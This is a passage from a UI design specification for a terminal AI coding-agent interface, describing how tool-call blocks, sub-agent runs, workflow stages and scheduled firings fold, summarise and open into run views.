preview of a checklist would fold away exactly the rows the reader keeps glancing at. Its fold
state is ONE state shared by every task-list card in the transcript — a click on any of them, or
`enter` at the block cursor, toggles them all — and it is remembered across sessions in
`ui.task-list-open`. The `✦ Tools` umbrella is the second block that folds to its
header, and every umbrella does (2026-09-18): it paints its header alone under a `▶`, or open under
a `▼` over every type row, and a click on the header, or `enter` at the block cursor on it, flips
it, the type rows and members a reader had opened surviving beneath the fold. Every umbrella header
— open, folded, running or settled — reads as its **Group summary** (2026-11-18): what its calls
did as verb phrases in the order each kind first ran, `✦ Read 3 files, ran 4 commands, edited 2
files +18 −5 · 1 failed`, with the edits' summed diffstat in the diff colours and the failed and
denied counts in the failure red, a live verb (`Reading 2 files`) while a call of that kind is in
flight, and a width fallback that ends at `Tools (N calls)` (`docs/layout/tool-layout.md`,
Vocabulary). Which fold holds an umbrella is decided in order. First, with `ui.tools-auto-collapse`
on (the default), a **settled** umbrella — something that will not join it follows it: its run's
reply or narration text has turned non-blank (it folds as that text first shows, not once it
commits, and stays folded through a stream reset and a re-streamed call joining it, unless one waits
on the user), or every call returned and a later entry of its run placed after it or its run over;
a new Turn starting is not a follower, and reasoning is not one, so a burst of Turns that each add
a call stands as one open umbrella until its follower comes (2026-11-23, `adr-0035-amend-1123`;
`docs/layout/tool-layout.md`, "Fold states and interaction") — that
the reader has not **touched** (clicked, or opened anything inside)
is folded whatever its size and whatever `ui.tools-open` says; a click on it opens that one alone
and writes nothing, and touched is session-only view state, so a resumed session shows every
umbrella collapsed. Every tool call is a tool group (2026-11-20, `adr-0035-amend-1120c`): a
groupable call standing alone is a **group of one**, the umbrella of that one call, its header the
Group summary that call earns (`✦ Read 1 file ⋯ ▼`) over the call's own block, with no type row;
it folds to that header line, opens and re-folds from it by every rule an umbrella's fold follows, live or settled,
auto-collapse on or off. The same rule folds a settled, untouched `✦ Sub-agents (N)` or
`✦ Skill (N)` group to its header line, a delegation or fetch standing alone being such a group
of one (`✦ Sub-agents (1)`, `✦ Skill (1)`). A group the reader has touched stays open, as the
reader left it, when the next Turn's call grows it, and auto-collapse never folds it again. A group's
header is a fold whatever auto-collapse says — a leader row running to `▼`/`▶`, flipped by a click
or `enter` on a session-only flag of its own, live or settled — and an auto-collapsed one opens alone,
writing nothing (`docs/layout/tool-layout.md`, "Fold states and interaction"). Otherwise — a live
umbrella, a touched one, or auto-collapse off — size decides whose state the flip is. A **large** umbrella — more type rows than `ui.tools-fold-over`
(default `5`; `0` makes none large), whatever the Turn is doing and wherever the umbrella sits, in
the transcript or a run view, live or replayed — shares ONE state with every large umbrella in the
transcript, the gesture on any of them toggling them all, remembered across sessions in
`ui.tools-open` beside `ui.task-list-open`. A small umbrella folds on its own session-only flag,
written nowhere, so it starts every session open; one that grows large follows the shared state from
then on. A folded umbrella with a call in flight keeps the header an open one has — the blinking
`✦`, the live verb, the counts climbing — and nothing else on the line. The start-up **session log** is the third
block that folds to its header (2026-11-12; "The start-up box", below): collapsed, it is its counted
header alone in the Tasks card's grammar — `✦ Session log (4 notes)`, `(1 note)` for one, `▶` on
the header, no note row and no `+N more lines` — and open it is every note uncapped under a `▼`.
Unlike `task_list`'s shared `ui.task-list-open`, its fold is **per-block and session-only**: a click
on the log, or `enter` at the block cursor on it, flips that one log and no other block, and the
state is written nowhere, so every log starts collapsed. Where the two rows go is the only thing the
shape decides:

- **A call with a target** spends **one** of them on its row, and only that one — the leader shape
  fills the width exactly and cuts the target to make it, and the `+N more lines` count of what it
  is hiding rides that row's own outcome slot (below) rather than a row beneath it. **No line of
  the body is shown collapsed.** One preview line out of a hundred said very little and cost every
  block in the scrollback a row; the count says the body **whole** — five hidden lines over a
  five-line output — in cells the row had spare.
- **A call with no target** has no body to hide, so the cap falls on its branch list instead: the
  first **two** branch lines, each clipped to a single row. It counts what it cut nowhere, having no
  outcome slot for a count to ride; its `▶` is what says there is more behind it. Clipping each line
  is what holds this shape to the budget at all — unclipped, one stray result's long blob soft-wraps
  a block as tall as the terminal is narrow.
- **A member of a group** gets **one** row and no marker, because a list's rows are one line each
  and what a member hides is reached by opening that member.

A diff is no exception and has none — its `+2 -2` in the outcome slot already says how big the
change is, so the hunks are worth a click rather than twenty permanent rows.

Whether a block hides anything is measured **at paint time, against the width being painted** — the
same render-time act on retained facts every truncation here is — so a block that hides nothing at
200 columns hides a clipped tail at 60, and narrowing the window alone can grow an indicator with
nothing about the entry changing. A **clipped target on its own** is enough: a bodiless call whose
path the row cut has a second state worth showing, and it is a click target and wears an indicator
exactly as a body-carrying one does.

Hiding a call's arguments — an unregistered tool's labelled arguments behind its target row, a
registered call that arrived without its target, a stray `result` —
costs nothing, because the **approval popup** is the surface a human approves an action on and it shows every
argument at decision time, each one under its own `name:` label (above); the transcript block is the
*record*, and a record may collapse. The two surfaces spell one call ONE way: an unrecognised call's
block labels its arguments exactly as the approval prompt does — one `name:` line per argument in
the order the model wrote them, the value's own real lines two spaces beneath, no braces around the
set and no quoted key names — and the same two exceptions hold, a blob with no names to label shown
as it arrived and a value with no flat shape indented as JSON under its own label. What differs
between the two is how many of those lines each surface seats, not what they say: the prompt shows
them whole because a decision is being made on them, the block collapses them to the one budget
because a record may collapse.

**Collapsed is the default, always** — including a call still in flight, a member of a group and a
sub-agent run still working. Only a click changes a block's state, so nothing ever expands or
collapses by itself: a block opened mid-flight streams its body live and stays open when the result
lands. Expanding a **framed delegation** is the one act that is no fold at all: it opens that run's
**run view** (below), which opens on the run's latest line and follows it as it grows. That is a
different *surface* rather than a fold state moving under the reader, so the rule above stands
untouched — a run has no expanded state for anything to change. The state is the view's alone — it is never encoded with the transcript, a resumed session
paints everything collapsed, and `/clear` forgets it with everything else.

**What a click means.** A motionless click — press and release in the same cell — **anywhere on a
block that hides something** toggles it, and the whole block is the surface, exactly as the whole of
a collapsed prompt is: a reader who wants the rest of a command's output puts the pointer on the
output rather than hunting for the one row that happens to be the header. Which element a click
lands on inside a nested block — a member, a type row, the umbrella header — is the canon spec's
deepest-wins rule, and the keyboard reaches those same targets through the block cursor the spec
specs. Every row a block paints means the one thing: the `+N more lines` count rides the leader
row's outcome slot rather than a line of its own, so no row is left whose click could only ever
open. A block that hides
nothing in either state marks no rows, and a click on it keeps its selection meaning — as a click
does everywhere else in the transcript. Any drag is a drag-select wherever it starts, marked rows
included: motion is what arbitrates, exactly as it already separates click-to-position from drag in
the prompt. **A drag held past the transcript's edge scrolls it.** On the top row of a scrolled-up
view the transcript scrolls up one line every ~50 ms; anywhere below its last row it scrolls down
`min(5, 1 + rows past the edge)` lines a step, the row right under it counting as none past. Each
step moves the selection's moving end onto the line just revealed — going up, the first line under
the sticky prompt, never the prompt it overlays. The scroll stops on release (which copies the whole
selection, however many screens it spans), when the pointer comes back inside the transcript, and
at the top or the bottom; reaching the bottom resumes following the tail. After a toggle the clicked row
keeps its screen position — content grows or shrinks around it, and the line under the cursor never
moves.

**The block wears its state where the click is.** The `▶`/`▼` pair sits where the canon spec puts it
— at the row's right edge, past the outcome slot — and it is painted in the faint
detail tone rather than the label's `tool-header` gold, so it reads as chrome beside the tool's
name instead of as the last letter of it. Its presence *is* the clickability hint, because the
affordance and the click-target rule are **one predicate**: an indicator appears exactly where a
click toggles something, so a row that hides nothing wears none, and a sub-agent run's head wears
one however short its
own report is. A delegation that got **no span at all** (above) wears one too, and wears it in
a group of one exactly as in a larger group: what its folded row holds back is the prompt it
carried, which no row of it ever shows, so the click opens onto that prompt. A delegation that
carried **no prompt at all** — an empty task, or a record replayed from before the text was kept —
is the exception the same predicate makes: it holds nothing back, so its row wears nothing. It is
granted whatever lifecycle the delegation is in, because there is always a reading behind the row
and only *which* one changes: while the child is still working — queued behind the parallel cap
included — the row opens that child's **run view** (below), and once the delegation is over it opens
the prompt in place. A member of a fan-out is therefore a way into its child from the moment it is
announced, exactly as the one member of a `✦ Sub-agents (1)` group is. The `+N more lines` count is apogee's own word too and is painted as one — the
`tool-marker` role, a soft blue-gray `#A0B0D0` under `dark`, no background and no bold weight, the
quieter sibling of the prompt block's `see more` (the `prompt-toggle` role) — so a body line
that happens to open with `+` can never be mistaken for it. It is **no longer a line**: it joins
the outcome slot on the leader row, after the middle dot the typed stats already speak in
(`exit 0 · +3 more lines`), so a call's own block, collapsed, is its header and one row. It is also the
first thing that row gives up — ahead of the dots and the target both — on a width too narrow to
seat it beside a target still worth reading; the `▶` says there is more either way. **The outcome
slot wears that same role**, in both states, with an open block's slot taking the role's brighter
step `tool-marker-bright`: the slot is apogee's reading of what the call came to — `12 lines`,
`exit 0 · 1.2s`, `+8 −3`, a quoted line lifted out of the body — and not a line the tool printed,
so it speaks in apogee's voice like the marker does rather than in the detail gray of the output it
summarises. Two verdicts override it and nothing else does. A failed call's red is the first; the
second is the `success` green of a **finished delegation's `done`** — the same role its done ✓
wears, so a run says it finished once in two places rather than twice in two colours. That
exception is anchored on the **delegation vocabulary** and reaches nothing else: it is the engine's
word for a run it drove to its own boundary, where a tool's `clean`, `PASS` or `exit 0` is that
tool's reading of its own work and stays in the marker tone, as does a run `capped at its step
cap`, which did not finish, one `stopped by you`, which did not finish either, one `not started ·
your message`, which a queued message pre-empted before it ran, and one that `ended
without a report`, which reached its boundary with nothing to hand back. Where both verdicts stand the red wins. Every other kind of summary,
promoted and quoted ones included, takes the marker tone. The sketch at the
top of this file shows both states side by side: a collapsed `Terminal` row over its remainder
marker, and a `Diff Preview` deliberately drawn open so the shape of a full body appears too — a
body being the one thing a collapsed row shows nothing of. The `Sub-agent` there
is drawn shut, which is the only shape a run wears in the conversation: opening one leaves the
transcript for its run view (below).

**An open block reads a step brighter.** The plain detail gray a block paints its target and
its body in has two tones, and they are two roles: the dim `muted` (`#8a8a8a` under
`dark`) while the block is collapsed, and `muted-bright` (`#b2b2b2`) once it — or, inside a group,
the member — is open, so what a reader opened stands out from the collapsed blocks around it
without being another colour. The pair is a **step along one ramp**, which is what every scheme has
to preserve rather than the direction of the step: under a light scheme "brighter" is the darker of
the two. It reaches the block's **text**
alone. The chrome keeps one tone in both states — the `▶`/`▼`, the `see less…` marker, an open
member's `│` gutter — because those are apogee's marks on the block rather than what the block has
to say, and brightening them alongside the content would make the affordances shout exactly where
the content was meant to. The outcome slot is off this ramp entirely (above): it walks the
`tool-marker` / `tool-marker-bright` pair, the same one step in the same direction, so an opened
block still lifts as a whole — except where a verdict has taken the slot, a failure's red or a
finished delegation's `success` green (above), and a verdict does not brighten: what it says is the
same in both states. Diff-coloured lines keep their red and green in both states too: the
colour already says which way a line went, and an emphasis step layered onto it would be a second
thing the same colour means.

**An answered question is an ordinary block, and that is the whole rule.** Once the human has
answered, the `Ask User` block carries the record of the exchange as its body (above), so
everything in this section falls on it with nothing added: its row wears the `▶`/`▼` indicator at
the edge, every row it paints is a toggle target, collapsed it is that one clipped row with the
`+N more lines` remainder in its slot and expanded it paints the whole record. It never folds into a group with
the question before it either — and that is now *said*, by the never-group flag its presenter sets
on the record, rather than falling out of the body it happens to carry. None of that is true while
the question is still on the screen, because the block has no body yet: it groups like any other
call, and unless the width clips its target it hides nothing and is no toggle target. The popup is
the surface a question is answered on, exactly as the approval popup is the surface an action is
approved on; the block is the *record*, and a record may collapse.

**A huge prompt collapses to three rows.** A send whose body soft-wraps to *more than three* rows —
a submitted `❯` prompt and a delivered `⧖` interjection alike, they are one shape — paints three:
the first two whole, the third truncated with the house ellipsis far enough to clear a gap, and
`see more (+N lines)…` right-aligned on that same row, where N is every wrapped row beyond the
three. The marker *rides* a content row rather than taking one of its own, which is what makes the
collapsed body exactly three rows — five with the block's `▄` and `▀` half rows (see the top of this
document), three on a colourless terminal that paints none — and it is painted in its own highlighted style — bold light
gray-blue on the block's own field — so what apogee is saying inside the block never reads as what
the human wrote. It stops **one column short of the block's right edge** rather than running flush
to it: the marker carries a background, and a highlight touching the boundary reads as clipped
text. That column is the block's own field, and it is paid for out of the content the row can hold,
never out of the marker. Expanded, the body paints in full — no content row is ever truncated to
make room — and `see less…` closes the block on a trailing row of its own.

**A skill a send invoked is painted where it stands.** The block carries no tag row naming it: the
`/token` inside the block's own text is painted in the `skill` role, the violet — the same colour the
prompt box gives a token that resolves, drawn on the block's own field (`chrome`) rather than the
input box's interior (`surface`), so the block still reads as one band — and the text of the send *is* the record of what the model was given.
The accent is painted onto the rows the block SHOWS, which makes it fall out of the collapse rather
than argue with it — a token on a row the cap hid simply is not painted, a token straddling a
soft-wrap is accented on every visible row it spans, and a token on the truncated third row is held
inside that row's own content so it can never reach across the gap and recolour the `see more` marker.
A drag-selection drawn over the block wins, as everywhere: selection is painted last.

The trigger is measured **at paint time, against the width being painted** — the same render-time
act on retained facts every truncation here is — so widening the window can open a prompt that was
collapsed and narrowing it can collapse one that was not, with nothing about the entry changing.
**The whole block is the toggle surface**: every row it paints, the marker row and the `see less…`
row included, so a motionless click anywhere in it flips the state in both directions, a drag from
any of those rows is a drag-select like any other, and the clicked row keeps its screen position across
the toggle. Collapsed is the default here too — the prompt just sent as much as every prompt of a
resumed session — and the state is the view's alone, never persisted. The sticky header shows the
block's **rendered state** and special-cases nothing: a collapsed huge prompt sticks as its
padded five-row shape — its three rows between the `▄` and `▀` half rows, which are part of the
block's range — a deliberately expanded one sticks expanded, self-inflicted and undone by one
click. A prompt block as tall as the screen sticks without its half rows: they are breathing room,
and on a frame with none to spare they would cover rows of the prompt itself.

**A sent image is named in the block.** A send that carried attached images closes its block with
one `attached: <name> (<size>)` row — several joined by ` · `, word for word the pending line that
sat above the box — on the block's own field, under the hanging indent; a send that was only images
puts the row under the `❯` marker itself, so it never leaves an empty block. It is one row at any
width, cut with the house ellipsis where it runs long, and it stands outside the three-row cap: a
collapsed prompt still ends with it. A text-only send paints no such row.

**A sub-agent run collapses to its call block.** The `Sub-agent` call block is the run's header
block, and in the conversation it is the whole of the run: it stands alone and the whole span
beneath it — every inner block — is elided, to be read in the run's own view (below). **Its target — the text leading its row — is the
delegation's name** when the call gave one, and the delegated task's first line when it did not, so
a fan-out reads as what each child is *for* rather than as several openings of one instruction. The
name is clipped and escape-stripped exactly as a task line is, and an unnamed delegation's header
is unchanged. Its summary is `N tool calls · <used>/<window> · 80 steps`, carried in the row's
outcome slot, and while the run works that is the whole of it: the line does **not** name the call
in flight. It
used to — the verb and shortened target of the open call, re-read on every frame — and that one
cell changed several times a second beside two that held still, which made the least durable thing
on the row the loudest one. Nothing it said is lost: every call it named has a block of its own
inside the run, one click away. The single live word the line still adds is **`· delegating`**,
and only while the most recent call open in the span is itself a sub-agent — the child has passed
the work on and has nothing of its own in flight, which is the one live fact its own blocks cannot
stand in for, the nested run they would show being collapsed too. The trailing cell is the **step
cap** the child runs under, as its started phase carried it — `· 80 steps` for the configured
delegate cap or the call's own lower `max_steps`, `· 80 steps (120 asked)` where the call asked for
more than the configured cap and was clamped to it, and no cell at all for an unbounded child. The
row wears it from the child's first tool call, which is what gives it a summary line to carry it,
and only while the run works: a finished row ends on its gist, the bound being history once the
child has reported. Once the report arrives the slot
carries the **report's first line**, or `· done` where the report was long enough to become a
body — unless the engine wrapped that report in an **outcome envelope**, which takes the slot
instead: `· capped at its step cap` where the step cap cut the run off mid-task (`· capped at
its token budget` / `· capped at its time limit` where one of its sibling bounds did — "capped",
because on screen "stopped" is the human's word alone, although the result head the engine hands
the parent model keeps its own wording), `· stopped by you` where the human stopped the run with `^x`
(ADR 0086 D4; the run view, below) — including a pooled run stopped while still queued, whose
result says the user stopped it before it started —
`· ended without a report` where the child reached its own boundary but handed back no report —
narration of a next step, a pasted file or dump, or the engine's `[delegate returned no report]`
marker, read with the same classifier the capped path judges a report by — and
`· steered by 2 messages` appended to whichever verdict stands where the human addressed the child
while it ran (ADR 0063 D3); a failed run's red slot carries that same steering cell after its
cause. A capped run still closes with a wrap-up report; the envelope takes the slot ahead of that
report's first line deliberately (ADR 0063), so the row says why the run ended rather than what
it managed to say last, and the capped child's closing report is read one level down, inside the
run view. A stopped run is folded the same way: the engine hands the parent what the run had done
as a partial result, which is not an error, and the row's `stopped by you` stands in the step cap's
marker tone with **no done ✓** beside it — the run did not finish, and nothing failed. The
no-report verdict is the row's reading alone: it is neither a failure nor a success, so it takes no
red and no green and reads in the step cap's marker tone, the row wears **no done ✓** beside it, and the parent model receives the result exactly as the engine wrote it. The ✓ itself is
earned per run — by that run's own child handing back a report, matched to its row by the run id
rather than the call id, so a sibling finishing first never ticks another row. The collapsed row is
the only place in the parent's conversation any of that can be read,
the run's own conversation being a level down. The count is **transitive** — every call in the span counts, whatever its
depth — so one number says how much work happened in there, at every nesting level by the same
rule. The middle cell is the other half of that summary: **how full the delegate's own context
got** (`12k/32k`), spelled in the unit-capped form the status line's gauge spells its window in so
the two readings on screen are read in one language, and placed between the count and the gist so
the gist — the one part with no bound on its length — is the one cell a narrow row gives up. Where
the width leaves the row too little of its target to be worth reading, the promote-guard swaps that
gist for the **engine's verdict** and the row reads the same line without it — `1 tool call · done`,
`2 tool calls · 12k/32k · capped at its step cap` — so the count and the fill survive every width
and nothing lands in a body, the report staying one click away in the run's own view (ADR 0063). It appears
**only once a reading exists**: a run whose child has not reported usage yet keeps the count alone
rather than trailing an empty separator, which is the gauge's own rule about a number with no scale
beside it. It **ticks as each of the child's Turns lands** and **freezes on the final reading**, so
a finished run goes on saying what it filled however long the scrollback holds it. And unlike the
count it is **not transitive**: each agent fills a window of its own, so a nested run's reading
rides that nested block and never accrues to the run above it. Its **limit half is the child's own
window** for the same reason: a run routed to the Sub-agent server (ADR 0045) is measured against
**that** server's window, so a 7k fill on an 8k grunt box reads `7k/8k` and not `7k/128k` against a
session window the child never had. A run that reports no window of its own is spelled against the
session's — which is every unrouted delegation, the child inheriting the parent's window verbatim,
and every reading recorded before the child's own travelled with it. A last cell closes the line where
the run went **somewhere else**: with delegations routed to the Sub-agent server (ADR 0045), a run
whose model is not the session's own names that model — `2 tool calls · 12k/32k · Found 4 gaps ·
qwen3-4b`, spelled the way the footer spells a model. It is the rarest cell on the row, present only
while routing is on and the target is bound to another model, which is why it takes the end and the
count and the fill keep the left; a same-model delegation renders exactly the line it always did.
Like the fill it is **frozen** when the reading lands and kept in the session record, so a resumed
session shows the model the run really used rather than the one it reopens on. A collapsed run is thereby the one
block that reads as a single summarised line: its own **report body is elided along with the
span**, because the summary slot already says that report's first line and no block prints the
same text twice in two adjacent rows. It counts no `+N more lines` either — the transitive
count is what says there is work behind the header, and the header is a toggle target however
short the report is, so nothing is unreachable. **A run's live text is inside the run from its
first token**: while the delegate is generating, the streamed preview paints inside the run that
produced it — shown in that run's own view, and elided with the whole span while the run is a
collapsed row in the conversation, where the blinking head and the status line's
`sub-agent · responding` already say a delegate is talking. A preview at the top level would say
the opposite: that this is the main agent's answer. **The header has no open shape to grow into**:
expanding a framed delegation opens its run view rather than unfolding the block, so the row the
reader leaves behind is the row they clicked — summary slot, gist and all — and the task, the
report and every inner block are read inside the view instead. Those inner blocks keep *their own
states*, each collapsed unless it was itself clicked open, and a delegation among them opens a view
of its own: the cascade is this one rule applied at every depth, not a special case.

**Concurrent delegates get one run each.** When a reply asks for several delegations at once
they run concurrently (ADR 0039), and the scrollback shows **one run per child, in the order
the calls were made** — the first `sub_agent` call is the first of them — each holding only its own
child's work; adjacent ones fold into the canon spec's `✦ Sub-agents (N)` list, one row per child,
and opening a row opens that child's run view. Nothing about a single run's shape changes: each is the
same collapsed call block
described above, in the same two tempi, under the same cap. What changes is that the grouping can
no longer be read off the nesting depth, because siblings share it: every delegated block belongs
to the run whose `sub_agent` call spawned it, and it is *placed* in that run's stretch of the
scrollback as it arrives, however the children's events interleave on the way in. So each block
counts its **own** tool calls, states its **own** context fill, and ticks with its **own** activity
phrase. The status line keeps **one slot per run** and shows the one the reader is standing in
(below): at the top level a single live delegate speaks under its own name — `repo-scout · reading`
where the delegation was **given a name**, `sub-agent · reading` where it named nothing or its run
block has not opened yet — and **two or more are merged into a count**, `2 sub-agents · working`,
because a row with space for one sentence had to pick a delegate out of the fan-out and flickered
between whichever spoke last. A child's live text follows its own block by the same rule: the streamed
preview paints inside the run that produced it, elided while that run is collapsed, and two
children talking at once neither share a block nor interleave a word. Expanding, collapsing,
clicking and resuming are unchanged — a per-child block is a tool block like any other, and a
session with one delegate at a time renders exactly as it always has.

**The live star.** While a block still contains an open call — a call whose result has not
landed, or a run whose report has not — its header glyph blinks: `✦` shows for half a second, then
its cell is bare for half a second. The bare phase is a space that holds the star's column, so the
label beside it never shifts. The phase is carried on the spinner's own tick, so the transcript
carries no timer of its own. A selection spanning that header drops when the glyph flips, which is
the keep-if-unchanged rule doing its ordinary job on a line that changed. When the result lands the
glyph settles to `✦` and the block repaints once, final. A workflow block's header blinks the
same way while its Workflow has not ended — waiting on an ask's answer included — and settles to
`✦` once it finishes, stops or fails; a workflow block replayed from a record never blinks. While a
turn is paused (an ask or an approval) the spinner's tick stops, and so every live star holds still.
A star blinks only while a Turn runs: at idle the tick may still turn for a wait the busy indicator
narrates (the status line's spinner, below), and that tick advances its glyph but never flips a star.

**The firing block.** A scheduled Firing wears this same shape and is deliberately not a tool call
of this session's: its header leads with `⟳ Schedule` — the glyph `/sessions` tags a Firing's record
with, so one run reads the same in the chat and in the browser — and the Schedule's name leads the
branch. The block appears when the Firing starts, carrying `firing now` beside that name and the
prompt as its body, and the *same* block is enriched in place when the run returns: it stays where
it was announced rather than moving to where it finished. The payoff is the run's **answer**, split
by the ordinary two-halves rule — an answer that comes to one line fills the row's outcome slot,
quoted; a
longer one leads the body with that slot holding the `+N more lines` alone, so the collapsed block
is the Schedule's name and a count of the answer with everything else behind it, and a
click is what shows the answer itself. Beneath the branch the body carries the
prompt (its first line led by `prompt: `, the one word that tells the two quoted voices apart), one
stats line (`2 turns · 4s`, a `· N denied` cell only when a gated action was actually refused, then
what the run cost — a `· 41k tokens` cell and a `· 2 sub-agents` cell, each only when the reading is
non-zero — and a `· faulted` cell, always the line's last, only when the engine ABANDONED the run's
final Turn), the line naming why it was
abandoned when one was (`final turn abandoned — …`, the lead alone when the fault named no cause),
one line for each thing the run found WRONG with the workspace's context files (`context: AGENTS.md
unreadable — …`, the standing-content warning) and none at all when the loading went as expected,
what an Auto Firing **changed** on disk (`changed — 2 files:` over one indented path per line, in
the order the run first wrote each — "changed", since a deletion's target and a move's source ride
in the list too) with the exact revert beneath it (`undo with: apogee undo <record-id>`, the very
command the headless and daemon reports name, and no line when the runner had none to offer),
neither shown at all on a run that wrote nothing,
and the record pointer (`saved as "…" — find it in /sessions`), dropped when nothing was persisted.
A failed Firing words its branch `error: …` and shows no answer — a partial answer under an error
reads as a result — while keeping the stats and any salvaged pointer. The `⟳` is **static**: a
star blinks only while this session's own Turn runs and this session is idle while a
Firing runs, so the header never blinks whatever the frame's phase, and the branch's own word is
what says the run is going. Everything else a Schedule does — created, skipped, stopped — stays a
one-line note: those are lifecycle facts with no body, and a block around them would be an empty
drawer.

**The workflow block.** A message that opens with a Recipe skill's `/<id>` runs that Recipe as a
Workflow before the model's first request, so there is no tool call to hang its progress on; it
gets one block of its own instead, appended when the Workflow starts and grown in place as it
runs. The header reads `✦ Workflow <name> — running` (`waiting for you` while an `ask` stage's
question is out, then `finished`, `stopped` or `failed`). Beneath it stands **one row per stage**
of the Plan, in its order, from the moment the Workflow starts — every stage is shown, not only the
ones that have begun. A stage row wears a delegation row's leader shape: the branch marker, the
stage's name, the dotted leader, and its state in the outcome slot — `pending`, `running`
(`2/5 · running` for a stage of more than one item), `waiting for you`, and once it has ended the
outcome the engine reports for it: `done`, `failed` (in the failure red — a merge that left no
report, a script that blocked), `stopped`, or `skipped` (its `when:` was false, or the stage it
works over was skipped). A stage that ended with every item `ok` earns the ✓. A stage a repeat
re-runs keeps **one** row that moves on to each round and says so, `round 2/3 · running` (`round
2` where the most rounds are not known). A stage that has not started, or was skipped, is painted
dim whole and has no ▶; a stage one of whose item runs has started wears ▶ at the block's edge,
because it now has something to open. Beneath the rows, in the detail tone: one line for each item whose receipt is
not `ok` (`<stage> · <item> — <status> — <summary>`), the question an `ask` stage waits on, and —
once the Workflow has ended — the totals line (`items N · ok a · partial b · blocked c`) and a
failed run's cause. An item that ended `ok` is read on its own row in its stage's view (below), not
here. The block has no fold of its own and always paints this way.

**A stage row opens its stage's work.** Each item of a Workflow is a child run with a **run head
of its own**, seated under the block and inside its span when the item's run starts: it opens as
that run's view, `^x` stops it, a message typed in its view reaches its child, and the gauge states
its fill, exactly as for a delegation — but it never groups into a `✦ Sub-agents (N)` list, and its
receipt folds onto it as the run's report. The head, the not-ok item lines, the stage view's rows,
the breadcrumb and the status line call an item by its **short name** — its path relative to the
workflow's folder, the folder itself read as the stage name, a path outside it as its basename —
never by an absolute label; a phase from an older record, which carries no short name, shows the
item's full label. Under a workflow block those item heads are not painted
in the conversation: the stage rows stand for them, and the item runs' own narration and tool calls
are read in their views. A motionless click on a stage row, or `⏎` on the block cursor, opens what
the row leads to — nothing for a stage none of whose items has started; the item's **run view**
directly for a stage of one item, run once, in one attempt; and a **stage view** (see "Run view",
below) for every other started stage. A retried item keeps one row, which opens its latest attempt.
`^x` on a stage row does nothing — a stage is not a run, and a whole Workflow is stopped from
`/workflows`.

**A `fan_out` card lists its items.** A Workflow a `fan_out` call starts draws no block: the call's
own block already stands, and since that Workflow has one stage the card paints **one enterable row
per item** beneath it, each the item's run head, opening that item's run view. The card's fold,
born collapsed, hides its own body and never those rows, and its result is the result lines.

**It reopens after a resume.** The record keeps the block's structure — its stages, their states
and rounds, and the finished items — beside its text, and keeps each item's run head, so a resumed
session paints the same stage rows, and they open read-only views over the item runs replayed
beside them. A Workflow still running when its record was written died with the engine that ran it:
on replay its running stages read `stopped`, and so does its header. A block from a record written
before the structure was kept paints its text, and the item rows its span holds stay painted
beneath it as the way into its runs. A recipe line starts only from an idle prompt with nothing
held — typed while the agent works, into a sub-agent's view, or with messages held, it is refused
with a note and left in the box.

---

## Run view

**Expanding a delegation opens it, and opening it takes the transcript.** A framed `Sub-agent`
row — reached by a motionless click anywhere on it, or by `⏎` on the block cursor — opens that run
as its **run view**: the transcript slot paints that one run and nothing else, rooted at the run's
own task, opened on its latest line and following it as it grows. Everything around the slot stays
exactly where it was — the top rule, the status line, the staged band, the prompt box and the
footer — so this is a pane inside apogee's own frame and never an alternate screen (ADR 0035), and
the conversation the reader left is one `esc` away rather than out of reach. A run has these two
shapes and no third: the collapsed row it wears in the conversation, and this. The
`✦ Sub-agents (N)` umbrella is unchanged and still opens **inline** to its member rows — each of
those rows is a collapsed run, and opening one opens its view.

```text
▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒
  ← main › scout                                                   esc back · ^x stop
▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒

❯ Take the second half of the survey

✦ Read
  ┕ a.txt ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ 2 lines

❯ What have you found so far

✦ So far a.txt, and it says hello.

▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔ centered session name ▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔
  ⠉⠹ scout · reading · 3s [total 01:04s]                           esc back · ^x stop
╭─────────────────────────────────────────────────────────────────────────────────────╮
│ Message scout…  ⏎ send · ↑ recall · esc back                                        │
╰─────────────────────────────────────────────────────────────────────────────────────╯
  workstation ✦ qwen3.6-27B-Q4_K_S.gguf                                  ◐ ask before
  ~/Repos/apogee
▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁
```

**A run's rows are the view's own rows.** Inside the view the delegate's blocks are rebased to the
transcript's own depth: no rail, no frame, no extra indent, and the full body column to wrap in —
one run read the way the conversation is read, which is the whole point of taking the slot rather
than nesting a frame inside it. The run's **task** leads the view as the first `❯` row, in the
place the human's own prompt takes at the top level, because the task is what was said to this
delegate; its report is its last `✦` row, said once, where it was said. A task too tall for the
collapsed cap folds under the ordinary prompt rule and opens on its own `see more`, and that fold
is the **view's** — the collapsed row the delegation wears in the conversation below is untouched
by it, and opens nothing but the view. The blocks between keep
*their own* fold states, a nested delegation among them is a collapsed row that opens a view of its
own, and everything the transcript does elsewhere — the scroll bar, the block cursor,
drag-selection, `see more`, the live star — it does here.

**The breadcrumb is the header, and it is the way back.** The view opens on a black band three rows
tall (`▒` in the sketch marks its two blank rows, which are painted, not empty), and its middle row
names the trail
from the human's own conversation down to the run on screen — `← main › planner › repo-scout`, one
crumb per level, each run named the way every other surface names it (the delegation's name, else
